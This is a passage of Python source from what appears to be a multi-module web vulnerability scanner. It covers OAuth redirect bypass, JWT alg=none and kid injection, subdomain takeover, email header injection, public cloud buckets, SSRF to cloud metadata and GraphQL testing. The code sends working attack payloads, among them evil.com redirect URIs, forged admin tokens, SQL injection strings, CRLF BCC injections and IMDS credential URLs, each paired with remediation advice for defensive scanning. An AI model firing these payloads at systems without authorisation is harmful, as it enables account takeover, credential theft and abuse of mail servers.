            for desc, test_url in test_cases:
                r = SESSION.get(test_url, timeout=TIMEOUT, verify=False)
                # If injected value appears in response — HPP reflected
                if "injected_hpp_value" in r.text and "injected_hpp_value" not in baseline_text:
                    add("hpp", {
                        "type": "HTTP Parameter Pollution",
                        "severity": "Medium",
                        "url": test_url,
                        "param": pname,
                        "detail": f"HPP: {desc}. Injected param value reflected — may bypass filters or override logic.",
                        "remediation": (
                            "1. Explicitly define expected parameters and types\n"
                            "2. Reject or ignore duplicate parameters\n"
                            "3. Use framework's param parsing consistently\n"
                            "4. Normalize parameter handling across front-end and back-end"),
                    })
                    vuln(f"HTTP Parameter Pollution — param '{pname}'", "Medium")
                    found = True
                    break
                # If response differs significantly from baseline (behavior changed)
                elif abs(len(r.text) - len(baseline_text)) > 500:
                    add("hpp", {
                        "type": "HTTP Parameter Pollution (Behavior Change)",
                        "severity": "Low",
                        "url": test_url,
                        "param": pname,
                        "detail": f"HPP with param '{pname}' changes response significantly — potential logic bypass",
                        "remediation": "Handle duplicate parameters consistently and explicitly.",
                    })
                    found = True
        except Exception:
            pass

    if not found:
        good("HTTP Parameter Pollution: No HPP vulnerability found")
    _module_done("hpp")


# ═══ MODULE 131 — OAUTH 2.0 / OIDC MISCONFIGURATION (v15.0) ═══════
def oauth_oidc_scan(url):
    """MODULE 131 — OAuth 2.0 and OIDC misconfiguration detection."""
    if _module_skip("oauth_oidc"):
        info("Skipping OAuth/OIDC (already done)"); return
    section("MODULE 131 — OAUTH 2.0 / OIDC MISCONFIGURATION","🔐")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    found  = False

    # Discover OAuth endpoints
    discovery_paths = [
        "/.well-known/openid-configuration",
        "/.well-known/oauth-authorization-server",
        "/oauth/authorize","/oauth/token","/oauth2/authorize","/oauth2/token",
        "/auth/oauth/v2/authorize","/api/oauth/authorize",
        "/connect/authorize","/connect/token","/identity/connect/authorize",
    ]

    oauth_config = {}
    auth_endpoint = None
    token_endpoint = None

    for path in discovery_paths:
        try:
            r = SESSION.get(base+path, timeout=TIMEOUT, verify=False)
            if r.status_code == 200:
                ct = r.headers.get("content-type","").lower()
                if "json" in ct:
                    try:
                        cfg = json.loads(r.text)
                        oauth_config = cfg
                        auth_endpoint  = cfg.get("authorization_endpoint","")
                        token_endpoint = cfg.get("token_endpoint","")
                        info(f"  OAuth: discovery at {base+path}")
                        # Check for PKCE requirement
                        pkce_required = cfg.get("code_challenge_methods_supported")
                        if not pkce_required:
                            add("oauth_oidc", {
                                "type": "OAuth: PKCE Not Enforced",
                                "severity": "Medium",
                                "url": base+path,
                                "detail": "OAuth server does not advertise PKCE support — authorization code interception attacks possible",
                                "remediation": "Enforce PKCE (S256) for all public clients. Set code_challenge_methods_supported.",
                            })
                            found = True
                    except Exception:
                        pass
                # Check for OAuth authorize endpoint
                elif r.status_code == 200 and "oauth" in path:
                    auth_endpoint = base + path
        except Exception:
            pass

    if auth_endpoint:
        # Test redirect_uri bypass
        redirect_bypasses = [
            "https://evil.com",
            "https://evil.com/callback",
            f"https://{parsed.netloc}.evil.com",
            f"https://{parsed.netloc}@evil.com",
            "javascript:alert(1)",
            "//evil.com",
            f"https://{parsed.netloc}/callback?next=https://evil.com",
        ]
        for ruri in redirect_bypasses:
            try:
                test_url = (f"{auth_endpoint}?response_type=code"
                            f"&client_id=test&redirect_uri={_ue(ruri)}"
                            f"&scope=openid&state=csrf_test")
                r = SESSION.get(test_url, timeout=TIMEOUT, verify=False,
                               allow_redirects=False)
                loc = r.headers.get("location","")
                if "evil.com" in loc or ruri in loc:
                    add("oauth_oidc", {
                        "type": "OAuth redirect_uri Bypass",
                        "severity": "Critical",
                        "url": test_url,
                        "redirect_uri": ruri,
                        "detail": f"OAuth server accepted redirect_uri='{ruri}' — attacker can steal authorization codes via open redirect",
                        "remediation": (
                            "1. Strictly validate redirect_uri against registered allowlist\n"
                            "2. Use exact string match (not prefix/suffix matching)\n"
                            "3. Reject any URL not registered at client registration\n"
                            "4. Enforce PKCE to mitigate code interception"),
                    })
                    vuln(f"OAuth redirect_uri bypass: {ruri}", "Critical")
                    found = True
                    break
            except Exception:
                pass

        # Test state parameter CSRF
        try:
            # Send auth request without state
            test_url = (f"{auth_endpoint}?response_type=code"
                        f"&client_id=test&redirect_uri={base}/callback&scope=openid")
            r = SESSION.get(test_url, timeout=TIMEOUT, verify=False,
                           allow_redirects=False)
            if r.status_code in (200, 302):
                add("oauth_oidc", {
                    "type": "OAuth: Missing state Parameter (CSRF)",
                    "severity": "High",
                    "url": test_url,
                    "detail": "OAuth authorization accepted without state parameter — CSRF attacks on OAuth flow possible",
                    "remediation": "Require and validate state parameter. Use cryptographically random, session-bound state values.",
                })
                vuln("OAuth missing state parameter (CSRF risk)", "High")
                found = True
        except Exception:
            pass

    if not found and not oauth_config:
        good("OAuth/OIDC: No OAuth endpoints found")
    elif not found:
        good("OAuth/OIDC: Endpoints found but no critical misconfigurations")
    _module_done("oauth_oidc")


# ═══ MODULE 132 — JWT ALGORITHM CONFUSION (v15.0) ═════════════════
def jwt_algorithm_confusion_scan(url):
    """MODULE 132 — JWT: alg=none, RS256→HS256 confusion, kid injection."""
    if _module_skip("jwt_confusion"):
        info("Skipping JWT Algorithm Confusion (already done)"); return
    section("MODULE 132 — JWT ALGORITHM CONFUSION","🔑")
    found = False

    # Try to get a JWT from the target
    tokens_found = []
    try:
        r = SESSION.get(url, timeout=TIMEOUT, verify=False)
        # Look for JWTs in cookies
        for name, val in SESSION.cookies.items():
            if val.count(".") == 2 and len(val) > 50:
                tokens_found.append(("cookie:"+name, val))
        # Look for JWTs in response headers
        for hname, hval in r.headers.items():
            if hval.count(".") == 2 and len(hval) > 50:
                tokens_found.append(("header:"+hname, hval))
        # Look for JWTs in response body (JSON)
        try:
            body = json.loads(r.text)
            for key in ["token","access_token","jwt","id_token","refresh_token"]:
                if key in body and isinstance(body[key], str) and body[key].count(".") == 2:
                    tokens_found.append((f"body:{key}", body[key]))
        except Exception:
            pass
        # Look in auth-related endpoints
        for ep in ["/api/token","/api/auth","/api/login","/api/jwt"]:
            try:
                rt = SESSION.post(_up(url).scheme+"://"+_up(url).netloc+ep,
                                  json={"username":"test","password":"test"},
                                  timeout=TIMEOUT, verify=False)
                try:
                    bd = json.loads(rt.text)
                    for key in ["token","access_token","jwt"]:
                        if key in bd and str(bd[key]).count(".") == 2:
                            tokens_found.append((f"login:{key}", str(bd[key])))
                except Exception:
                    pass
            except Exception:
                pass
    except Exception:
        pass

    if not tokens_found:
        good("JWT: No JWT tokens found to test")
        _module_done("jwt_confusion"); return

    info(f"JWT: found {len(tokens_found)} token(s)")

    for source, token in tokens_found[:3]:
        try:
            import base64 as _b64

            def _b64d(s):
                s += "=="*((4-len(s)%4)%4)
                try: return json.loads(_b64.urlsafe_b64decode(s).decode())
                except Exception: return {}

            parts = token.split(".")
            if len(parts) != 3: continue
            header  = _b64d(parts[0])
            payload = _b64d(parts[1])
            info(f"  JWT [{source}] alg={header.get('alg','?')} sub={payload.get('sub','?')}")

            # Test 1: alg=none attack
            none_header  = _b64.urlsafe_b64encode(
                json.dumps({"alg":"none","typ":"JWT"}).encode()).rstrip(b"=").decode()
            # Modify payload — escalate privileges
            test_payload = dict(payload)
            test_payload["role"]   = "admin"
            test_payload["admin"]  = True
            test_payload["is_admin"] = True
            none_payload = _b64.urlsafe_b64encode(
                json.dumps(test_payload).encode()).rstrip(b"=").decode()
            none_token = f"{none_header}.{none_payload}."  # Empty signature

            # Try the none-alg token
            test_ep = url
            r_none = SESSION.get(test_ep, timeout=TIMEOUT, verify=False,
                                  headers={"Authorization": f"Bearer {none_token}"})
            if r_none.status_code == 200:
                resp_l = r_none.text.lower()
                if any(s in resp_l for s in ["admin","profile","account","success","user"]):
                    add("jwt_confusion", {
                        "type": "JWT Algorithm None Attack",
                        "severity": "Critical",
                        "url": test_ep,
                        "source": source,
                        "detail": "Server accepted JWT with alg=none and no signature — anyone can forge arbitrary tokens",
                        "remediation": (
                            "1. Explicitly whitelist allowed algorithms (HS256, RS256)\n"
                            "2. Never accept alg=none\n"
                            "3. Use a JWT library that rejects none by default\n"
                            "4. Validate algorithm before verifying signature"),
                    })
                    vuln("JWT alg=none accepted — tokens can be forged!", "Critical")
                    found = True

            # Test 2: kid header injection (SQL / path traversal)
            kid_payloads = [
                "../../dev/null",           # Path traversal — empty key
                "' UNION SELECT 'secret'--", # SQL injection in kid
                "/dev/null",
            ]
            for kid in kid_payloads:
                kid_header = _b64.urlsafe_b64encode(
                    json.dumps({"alg":"HS256","typ":"JWT","kid":kid}).encode()
                ).rstrip(b"=").decode()
                kid_token = f"{kid_header}.{none_payload}.c2VjcmV0"
                try:
                    r_kid = SESSION.get(test_ep, timeout=TIMEOUT, verify=False,
                                        headers={"Authorization":f"Bearer {kid_token}"})
                    if r_kid.status_code not in (401, 403):
                        add("jwt_confusion", {
                            "type": "JWT kid Header Injection",
                            "severity": "High",
                            "url": test_ep,
                            "kid": kid,
                            "detail": f"JWT kid='{kid}' not rejected — may allow path traversal or SQL injection in key lookup",
                            "remediation": "Validate and sanitize kid header value. Use a fixed allowlist of key IDs.",
                        })
                        vuln(f"JWT kid injection: kid='{kid}'", "High")
                        found = True
                        break
                except Exception:
                    pass

        except Exception as _e:
            pass

    if not found:
        good("JWT: No algorithm confusion vulnerabilities found")
    _module_done("jwt_confusion")


# ═══ MODULE 133 — SUBDOMAIN TAKEOVER (v15.0) ══════════════════════
def subdomain_takeover_scan(url):
    """MODULE 133 — Subdomain takeover: dangling DNS to unclaimed services."""
    if _module_skip("sub_takeover"):
        info("Skipping Subdomain Takeover (already done)"); return
    section("MODULE 133 — SUBDOMAIN TAKEOVER","🌐")
    parsed = _up(url)
    host   = parsed.netloc.split(":")[0]
    # Get base domain
    parts = host.split(".")
    if len(parts) > 2:
        base_domain = ".".join(parts[-2:])
    else:
        base_domain = host
    found  = False

    # Fingerprints for takeover-vulnerable services
    takeover_fingerprints = {
        "github.io":          "There isn't a GitHub Pages site here",
        "amazonaws.com":      ["NoSuchBucket","The specified bucket does not exist"],
        "s3.amazonaws.com":   ["NoSuchBucket"],
        "cloudfront.net":     "Bad request",
        "heroku.com":         "No such app",
        "herokudns.com":      "No such app",
        "azurewebsites.net":  "404 Web Site not found",
        "azure.com":          "404 - web app not found",
        "fastly.net":         "Fastly error",
        "shopify.com":        "Sorry, this shop is currently unavailable",
        "shopifypreview.com": "Sorry, this shop is currently unavailable",
        "zendesk.com":        "Help Center Closed",
        "ghost.io":           "Failed to load resource",
        "bitbucket.io":       "Repository not found",
        "pantheon.io":        "The gods are smiling upon you",
        "unbouncepages.com":  "The requested URL was not found",
        "surge.sh":           "project not found",
        "netlify.com":        "Not Found - Request ID",
        "readme.io":          "Project doesnt exist",
        "readthedocs.io":     "Project not found",
        "feedpress.me":       "The feed has not been found",
        "statuspage.io":      "You are being redirected",
        "tilda.ws":           "Please renew your subscription",
        "mailchimp.com":      "Invalid Mailchimp List ID",
        "smugmug.com":        "SmugMug",
        "campaignmonitor.com":"Trying to access your account",
        "cargocollective.com":"If you're the owner of this website",
        "launchrock.com":     "It looks like you may have taken a wrong turn",
    }

    # Get CNAME chain for the main domain and common subdomains
    test_subs = [
        f"www.{base_domain}", f"mail.{base_domain}", f"dev.{base_domain}",
        f"staging.{base_domain}", f"beta.{base_domain}", f"app.{base_domain}",
        f"api.{base_domain}", f"cdn.{base_domain}", f"static.{base_domain}",
        f"assets.{base_domain}", f"media.{base_domain}", f"help.{base_domain}",
        f"support.{base_domain}", f"docs.{base_domain}", f"blog.{base_domain}",
        f"shop.{base_domain}", f"store.{base_domain}", f"admin.{base_domain}",
    ]

    for sub in test_subs:
        try:
            # DNS CNAME lookup
            import subprocess as _sp
            result = _sp.run(["dig", "+short", "CNAME", sub],
                             capture_output=True, text=True, timeout=5)
            cname = result.stdout.strip().lower()
            if not cname:
                # Try A record + compare
                result_a = _sp.run(["dig", "+short", "A", sub],
                                   capture_output=True, text=True, timeout=5)
                if not result_a.stdout.strip():
                    continue
            # Check if CNAME points to a vulnerable service
            for svc_domain, fingerprint in takeover_fingerprints.items():
                if svc_domain in cname:
                    # Try to fetch the subdomain
                    try:
                        r = SESSION.get(f"https://{sub}", timeout=TIMEOUT, verify=False)
                        resp_text = r.text
                        fps = fingerprint if isinstance(fingerprint, list) else [fingerprint]
                        if any(fp.lower() in resp_text.lower() for fp in fps):
                            add("sub_takeover", {
                                "type": "Subdomain Takeover",
                                "severity": "High",
                                "url": f"https://{sub}",
                                "subdomain": sub,
                                "cname": cname,
                                "service": svc_domain,
                                "detail": (
                                    f"{sub} → CNAME → {cname} ({svc_domain}) — "
                                    f"service shows '{fps[0][:50]}'. "
                                    "Attacker can claim this service and serve content on your subdomain."),
                                "remediation": (
                                    f"1. Remove DNS CNAME for {sub} if the service is decommissioned\n"
                                    f"2. Or re-claim the resource on {svc_domain}\n"
                                    "3. Audit all subdomains regularly\n"
                                    "4. Use automated subdomain monitoring"),
                            })
                            vuln(f"Subdomain Takeover: {sub} → {svc_domain}", "High")
                            found = True
                    except Exception:
                        pass
        except Exception:
            pass

    if not found:
        good("Subdomain Takeover: No dangling subdomains found")
    _module_done("sub_takeover")


# ═══ MODULE 134 — EMAIL HEADER INJECTION (v15.0) ══════════════════
def email_header_injection_scan(url):
    """MODULE 134 — Email header injection via contact/registration forms."""
    if _module_skip("email_inject"):
        info("Skipping Email Header Injection (already done)"); return
    section("MODULE 134 — EMAIL HEADER INJECTION","✉")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    found  = False

    form_paths = ["/contact","/contact-us","/support","/feedback",
                  "/help","/mail","/email","/inquiry","/message","/report"]

    # Email injection payloads
    payloads = [
        ("test@test.com\nCC: injected@evil.com",          "CRLF CC injection"),
        ("test@test.com\r\nBCC: spy@evil.com",            "CRLF BCC injection"),
        ("test@test.com%0aBCC:spy@evil.com",              "URL-encoded newline BCC"),
        ("test@test.com%0d%0aCC:injected@evil.com",       "URL-encoded CRLF CC"),
        ("test@test.com\nContent-Type: text/html",        "Content-Type injection"),
        ('"test@test.com"\r\nCC:test2@evil.com',          "Quoted CRLF"),
        ("test%40evil.com%0a%0d",                         "Double CRLF encoded"),
    ]

    for path in form_paths:
        ep = base + path
        try:
            # GET to find form
            r = SESSION.get(ep, timeout=TIMEOUT, verify=False)
            if r.status_code != 200: continue
            page_l = r.text.lower()
            if not any(s in page_l for s in ["email","contact","message","name","subject"]):
                continue
            # Form found
            for payload, desc in payloads:
                try:
                    pr = SESSION.post(ep, data={
                        "email":   payload,
                        "name":    "Test User",
                        "subject": "Test",
                        "message": "Test message",
                        "body":    "Test message",
                    }, timeout=TIMEOUT, verify=False)
                    resp_l = pr.text.lower()
                    # Success without error (email likely sent with injected headers)
                    if pr.status_code in (200, 302) and not any(
                            s in resp_l for s in ["invalid","error","failed","invalid email"]):
                        add("email_inject", {
                            "type": "Email Header Injection",
                            "severity": "Medium",
                            "url": ep,
                            "payload": payload,
                            "detail": f"Email form at {ep} accepted header-injection payload ({desc}) without rejection — attacker can add CC/BCC to spam or phish victims via your server",
                            "remediation": (
                                "1. Validate email fields: reject newlines (\\r, \\n)\n"
                                "2. Use email library's safe header functions\n"
                                "3. Whitelist allowed characters in name/subject fields\n"
                                "4. Never interpolate user input directly into email headers"),
                        })
                        vuln(f"Email Header Injection at {ep} — {desc}", "Medium")
                        found = True
                        break
                except Exception:
                    pass
        except Exception:
            pass

    if not found:
        good("Email Header Injection: No injection found")
    _module_done("email_inject")


# ═══ MODULE 135 — CLOUD STORAGE MISCONFIGURATION (v15.0) ══════════
def cloud_storage_scan(url):
    """MODULE 135 — AWS S3, GCS, Azure Blob public bucket detection."""
    if _module_skip("cloud_storage"):
        info("Skipping Cloud Storage (already done)"); return
    section("MODULE 135 — CLOUD STORAGE MISCONFIGURATION","☁")
    parsed = _up(url)
    host   = parsed.netloc.split(":")[0]
    # Derive bucket name guesses from domain
    parts = host.replace("www.","").split(".")
    org   = parts[0]
    found = False

    bucket_guesses = [
        org, f"{org}-backup", f"{org}-data", f"{org}-assets",
        f"{org}-static", f"{org}-media", f"{org}-files", f"{org}-uploads",
        f"{org}-dev", f"{org}-prod", f"{org}-staging", f"{org}-private",
        f"{org}-public", f"{org}-cdn", f"{org}-logs", f"{org}-reports",
        host.replace(".","-"), host.replace(".",""),
    ]

    # S3 endpoints
    s3_regions = ["us-east-1","us-west-2","eu-west-1","ap-southeast-1"]
    s3_signs   = ["ListBucketResult","Contents","KeyCount","NoSuchBucket"]
    s3_public   = ["ListBucketResult","<Contents>"]

    for bucket in bucket_guesses[:8]:
        # Test AWS S3
        for region in s3_regions[:2]:
            s3_url = f"https://{bucket}.s3.{region}.amazonaws.com/"
            try:
                r = SESSION.get(s3_url, timeout=TIMEOUT, verify=False)
                if r.status_code == 200 and any(s in r.text for s in s3_public):
                    # Count files
                    file_count = r.text.count("<Key>")
                    add("cloud_storage", {
                        "type": "Public S3 Bucket",
                        "severity": "Critical",
                        "url": s3_url,
                        "bucket": bucket,
                        "files": file_count,
                        "region": region,
                        "detail": f"S3 bucket '{bucket}' in {region} is publicly readable — {file_count} objects visible",
                        "remediation": (
                            "1. Set bucket ACL to private\n"
                            "2. Enable S3 Block Public Access\n"
                            "3. Use bucket policies to restrict access\n"
                            "4. Enable S3 access logging and CloudTrail"),
                    })
                    vuln(f"Public S3 Bucket: {s3_url} ({file_count} files)", "Critical")
                    found = True
                elif r.status_code == 200 and "AccessDenied" not in r.text:
                    info(f"  S3: bucket '{bucket}' exists but private")
            except Exception:
                pass

        # Test GCS (Google Cloud Storage)
        gcs_url = f"https://storage.googleapis.com/{bucket}/"
        try:
            r = SESSION.get(gcs_url, timeout=TIMEOUT, verify=False)
            if r.status_code == 200 and ("ListBucketResult" in r.text or "<item>" in r.text):
                add("cloud_storage", {
                    "type": "Public GCS Bucket",
                    "severity": "Critical",
                    "url": gcs_url,
                    "bucket": bucket,
                    "detail": f"GCS bucket '{bucket}' is publicly readable",
                    "remediation": (
                        "1. Remove allUsers/allAuthenticatedUsers from bucket IAM\n"
                        "2. Enable Uniform Bucket-Level Access\n"
                        "3. Audit bucket permissions regularly"),
                })
                vuln(f"Public GCS Bucket: {gcs_url}", "Critical")
                found = True
        except Exception:
            pass

        # Test Azure Blob Storage
        azure_url = f"https://{bucket}.blob.core.windows.net/$web?restype=container&comp=list"
        try:
            r = SESSION.get(azure_url, timeout=TIMEOUT, verify=False)
            if r.status_code == 200 and ("EnumerationResults" in r.text or "<Blobs>" in r.text):
                add("cloud_storage", {
                    "type": "Public Azure Blob Container",
                    "severity": "Critical",
                    "url": azure_url,
                    "account": bucket,
                    "detail": f"Azure Blob container '{bucket}' is publicly readable",
                    "remediation": (
                        "1. Set container access to Private\n"
                        "2. Use SAS tokens for authorized access\n"
                        "3. Enable Azure Defender for Storage"),
                })
                vuln(f"Public Azure Blob: {azure_url}", "Critical")
                found = True
        except Exception:
            pass

    if not found:
        good("Cloud Storage: No public cloud buckets found")
    _module_done("cloud_storage")


# ═══ MODULE 136 — AWS IMDS / SSRF CHAIN (v15.0) ══════════════════
def aws_imds_ssrf_scan(url):
    """MODULE 136 — AWS IMDSv1 SSRF via URL parameters and headers."""
    if _module_skip("aws_imds"):
        info("Skipping AWS IMDS SSRF (already done)"); return
    section("MODULE 136 — AWS IMDS SSRF CHAIN","☁")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    params = parse_qs(parsed.query)
    found  = False

    # Cloud metadata endpoints
    metadata_urls = [
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://169.254.169.254/latest/meta-data/hostname",
        "http://[::ffff:169.254.169.254]/latest/meta-data/",  # IPv6-mapped
        "http://169.254.169.254.nip.io/latest/meta-data/",    # DNS rebind
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/",
        "http://169.254.169.254/metadata/v1/",                # DigitalOcean
        "http://100.100.100.200/latest/meta-data/",           # Alibaba Cloud
        "http://169.254.169.254/openstack/latest/meta_data.json",  # OpenStack
    ]

    # SSRF params to try
    ssrf_params = list(params.keys()) if params else []
    ssrf_params += ["url","redirect","next","target","src","source","fetch",
                    "load","path","data","resource","page","file","img","image"]
    ssrf_params = list(set(ssrf_params))

    imds_signs = ["ami-id","instance-id","security-credentials","meta-data",
                  "hostname","availability-zone","computeMetadata",
                  "serviceaccounts","iam/","local-hostname",
                  "AccessKeyId","SecretAccessKey","Token","Expiration"]

    for pname in ssrf_params[:5]:
        for meta_url in metadata_urls[:5]:
            ep = f"{base}{parsed.path}?{pname}={_ue(meta_url)}"
            try:
                r = SESSION.get(ep, timeout=TIMEOUT, verify=False)
                resp_l = r.text.lower()
                if any(s.lower() in resp_l for s in imds_signs):
                    sev = "Critical"
                    add("aws_imds", {
                        "type": "SSRF → AWS IMDS / Cloud Metadata",
                        "severity": sev,
                        "url": ep,
                        "param": pname,
                        "metadata_url": meta_url,
                        "detail": (
                            f"SSRF via param '{pname}' fetches cloud metadata from {meta_url}. "
                            "If IAM credentials are exposed, full AWS account takeover is possible."),
                        "remediation": (
                            "1. Upgrade to IMDSv2 (require PUT token for metadata access)\n"
                            "2. Validate and restrict all URL parameters\n"
                            "3. Block 169.254.169.254 at network level for web servers\n"
                            "4. Use VPC endpoint policies to restrict IMDS access\n"
                            "5. Implement SSRF-safe URL fetcher (allowlist of domains)"),
                    })
                    vuln(f"SSRF → Cloud IMDS via param '{pname}'", sev)
                    found = True
                    break
            except Exception:
                pass

    # Also test via HTTP headers (SSRF via Host/Referer/X-Forwarded)
    for meta_url in metadata_urls[:3]:
        try:
            r = SESSION.get(url, timeout=TIMEOUT, verify=False,
                           headers={"X-Forwarded-For": "169.254.169.254",
                                    "X-Real-IP": "169.254.169.254"})
            if any(s.lower() in r.text.lower() for s in imds_signs):
                add("aws_imds", {
                    "type": "SSRF via Header → Cloud Metadata",
                    "severity": "Critical",
                    "url": url,
                    "detail": "Cloud metadata accessible via IP spoofing headers",
                    "remediation": "Do not use X-Forwarded-For for server-side requests. Use IMDSv2.",
                })
                vuln("SSRF via Header → Cloud Metadata", "Critical")
                found = True
        except Exception:
            pass

    if not found:
        good("AWS IMDS SSRF: No cloud metadata access via SSRF")
    _module_done("aws_imds")


# ═══ MODULE 137 — CERTIFICATE TRANSPARENCY RECON (v15.0) ══════════
def cert_transparency_recon(url):
    """MODULE 137 — Passive subdomain discovery via Certificate Transparency logs."""
    if _module_skip("cert_trans"):
        info("Skipping Certificate Transparency Recon (already done)"); return
    section("MODULE 137 — CERTIFICATE TRANSPARENCY RECON (Passive)","🔍")
    parsed = _up(url)
    host   = parsed.netloc.split(":")[0]
    if _is_ip_or_local(host):
        info(f"Target '{host}' is an IP/localhost — no domain for CT logs, skipping")
        _module_done("cert_trans"); return
    parts  = host.split(".")
    domain = ".".join(parts[-2:]) if len(parts)>1 else host
    found  = False

    try:
        # Query crt.sh API
        ct_url = f"https://crt.sh/?q=%.{domain}&output=json"
        info(f"  CT Recon: querying crt.sh for *.{domain}")
        r = SESSION.get(ct_url, timeout=15, verify=False)
        if r.status_code == 200:
            try:
                entries = json.loads(r.text)
                subdomains = set()
                for e in entries:
                    name = e.get("name_value","").lower()
                    for sub in name.split("\n"):
                        sub = sub.strip().lstrip("*.")
                        if sub and sub.endswith(domain) and sub != domain:
                            subdomains.add(sub)
                # Look for sensitive subdomains
                sensitive = [s for s in subdomains if any(
                    kw in s for kw in ["admin","api","dev","staging","test","beta",
                                       "internal","vpn","mail","ftp","ssh","db",
                                       "database","backup","secret","private","corp",
                                       "intranet","confluence","jira","jenkins","git",
                                       "gitlab","github","sonar","kibana","elastic"])]
                common = sorted(subdomains)[:30]
                if subdomains:
                    add("cert_trans", {
                        "type": "Certificate Transparency — Subdomains Discovered",
                        "severity": "Info",
                        "url": f"https://crt.sh/?q=%.{domain}",
                        "domain": domain,
                        "total_found": len(subdomains),
                        "sensitive": sensitive[:10],
                        "sample": common[:15],
                        "detail": (
                            f"CT logs reveal {len(subdomains)} unique subdomains for {domain}. "
                            f"Sensitive ones: {sensitive[:5]}. "
                            "These are passive findings — no active scanning required."),
                        "remediation": (
                            "1. Audit all discovered subdomains for exposed services\n"
                            "2. Remove unused/decommissioned subdomains from DNS\n"
                            "3. Avoid creating obvious subdomain names for internal services\n"
                            "4. Test all discovered subdomains with this scanner"),
                    })
                    info(f"  CT Recon: {len(subdomains)} subdomains, {len(sensitive)} sensitive")
                    if sensitive:
                        vuln(f"CT Recon: sensitive subdomains exposed: {sensitive[:5]}", "Medium")
                        found = True
                    else:
                        good(f"CT Recon: {len(subdomains)} subdomains found (no obviously sensitive ones)")
            except Exception as _e:
                warn(f"CT Recon parse error: {_e}")
    except Exception as _e:
        warn(f"CT Recon error: {_e}")

    if not found:
        good("Certificate Transparency: Recon complete")
    _module_done("cert_trans")


# ═══ MODULE 138 — GRAPHQL DEEP TESTING (v15.0) ════════════════════
def graphql_deep_scan(url):
    """MODULE 138 — GraphQL: Introspection, batching DoS, field suggestion, injection."""
    if _module_skip("graphql_deep"):
        info("Skipping GraphQL Deep (already done)"); return
    section("MODULE 138 — GRAPHQL DEEP TESTING","⬡")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    found  = False

    gql_paths = ["/graphql","/api/graphql","/graphql/api","/gql","/api/gql",
                 "/v1/graphql","/v2/graphql","/graph","/graphiql","/playground"]

    hdrs = {"Content-Type":"application/json","Accept":"application/json"}
    gql_ep = None

    # Find GraphQL endpoint
    for path in gql_paths:
        try:
            r = SESSION.post(base+path, json={"query":"{__typename}"},
                             headers=hdrs, timeout=TIMEOUT, verify=False)
            if r.status_code == 200 and ("__typename" in r.text or "data" in r.text):
                gql_ep = base + path
                info(f"  GraphQL: endpoint found at {gql_ep}")
                break
        except Exception:
            pass

    if not gql_ep:
        good("GraphQL Deep: No GraphQL endpoint found")
        _module_done("graphql_deep"); return

    # Test 1: Full introspection schema dump
    introspection_q = """{"query":"{ __schema { queryType { name } mutationType { name }
      types { name kind fields { name args { name type { name kind ofType { name }}} } } } }"}"""
    try:
        r = SESSION.post(gql_ep, data=introspection_q.encode(),
                         headers=hdrs, timeout=TIMEOUT, verify=False)
        if r.status_code == 200 and "__schema" in r.text:
            schema_size = len(r.text)
            # Look for sensitive types
            sensitive_types = ["User","Admin","Password","Token","Secret","Config",
                               "Payment","CreditCard","ApiKey","AuthToken"]
            exposed = [t for t in sensitive_types if t in r.text]
            add("graphql_deep", {
                "type": "GraphQL Introspection Enabled",
                "severity": "Medium",
                "url": gql_ep,
                "schema_size": schema_size,
                "sensitive_types": exposed[:5],
                "detail": f"GraphQL introspection exposes full schema ({schema_size} bytes). Sensitive types: {exposed[:5]}",
                "remediation": (
                    "1. Disable introspection in production\n"
                    "2. Use schema allowlisting\n"
                    "3. Implement query depth limiting\n"
                    "4. Add query complexity analysis"),
            })
            vuln(f"GraphQL Introspection enabled — {len(exposed)} sensitive types exposed", "Medium")
            found = True
    except Exception:
        pass

    # Test 2: Batching DoS attack
    try:
        batch_size = 100
        batch_payload = json.dumps([{"query":"{__typename}"}] * batch_size)
        t0 = time.time()
        r = SESSION.post(gql_ep, data=batch_payload.encode(),
                         headers=hdrs, timeout=30, verify=False)
        elapsed_t = time.time() - t0
        if r.status_code == 200 and elapsed_t > 2:
            add("graphql_deep", {
                "type": "GraphQL Batching DoS",
                "severity": "High",
                "url": gql_ep,
                "batch_size": batch_size,
                "elapsed": f"{elapsed_t:.2f}s",
                "detail": f"GraphQL accepts {batch_size}-query batch in {elapsed_t:.2f}s — amplified DoS possible without rate limiting",
                "remediation": (
                    "1. Limit batch size (max 10 queries per batch)\n"
                    "2. Implement query complexity scoring\n"
                    "3. Add per-user rate limiting\n"
                    "4. Set request timeout"),
            })
            vuln(f"GraphQL Batching DoS — {batch_size} queries accepted ({elapsed_t:.1f}s)", "High")
            found = True
    except Exception:
        pass

    # Test 3: Field suggestion (reveals hidden fields)
    try:
        r = SESSION.post(gql_ep, json={"query":"{user{pasword}}"},  # typo
                         headers=hdrs, timeout=TIMEOUT, verify=False)
        if "suggestion" in r.text.lower() or "did you mean" in r.text.lower():
            import re as _re2
            suggestions = _re2.findall(r'"([^"]+)"[^"]*suggestion|did you mean[^"]*"([^"]+)"',
                                       r.text, _re2.IGNORECASE)
            add("graphql_deep", {
                "type": "GraphQL Field Suggestion Enabled",
                "severity": "Low",
                "url": gql_ep,
                "detail": "GraphQL suggests correct field names on typos — reveals hidden schema fields to attackers",
                "remediation": "Disable field suggestions in production GraphQL configuration.",
            })
            found = True
    except Exception:
        pass

    # Test 4: GraphQL injection via variables
    injection_queries = [
        '{"query":"query($id:ID!){user(id:$id){name email}}","variables":{"id":"1 OR 1=1"}}',
        '{"query":"{user(username:\\"admin\\"){id name email role}}"}',
        '{"query":"{users{id name email password}}"}',  # Overfetching
    ]
    for q in injection_queries:
        try:
            r = SESSION.post(gql_ep, data=q.encode(), headers=hdrs,
                             timeout=TIMEOUT, verify=False)
            resp_l = r.text.lower()
            if ("password" in resp_l or "email" in resp_l) and "data" in resp_l:
                add("graphql_deep", {
                    "type": "GraphQL Data Overfetching / Injection",
                    "severity": "High",
                    "url": gql_ep,
                    "query": q[:100],
                    "detail": "GraphQL returns sensitive fields (password/email) without authorization check",
                    "remediation": (
                        "1. Implement field-level authorization\n"
                        "2. Never expose password hashes via GraphQL\n"
                        "3. Use persisted queries only in production"),
                })
                vuln("GraphQL Data Overfetching — sensitive fields exposed", "High")
                found = True
                break
        except Exception:
            pass
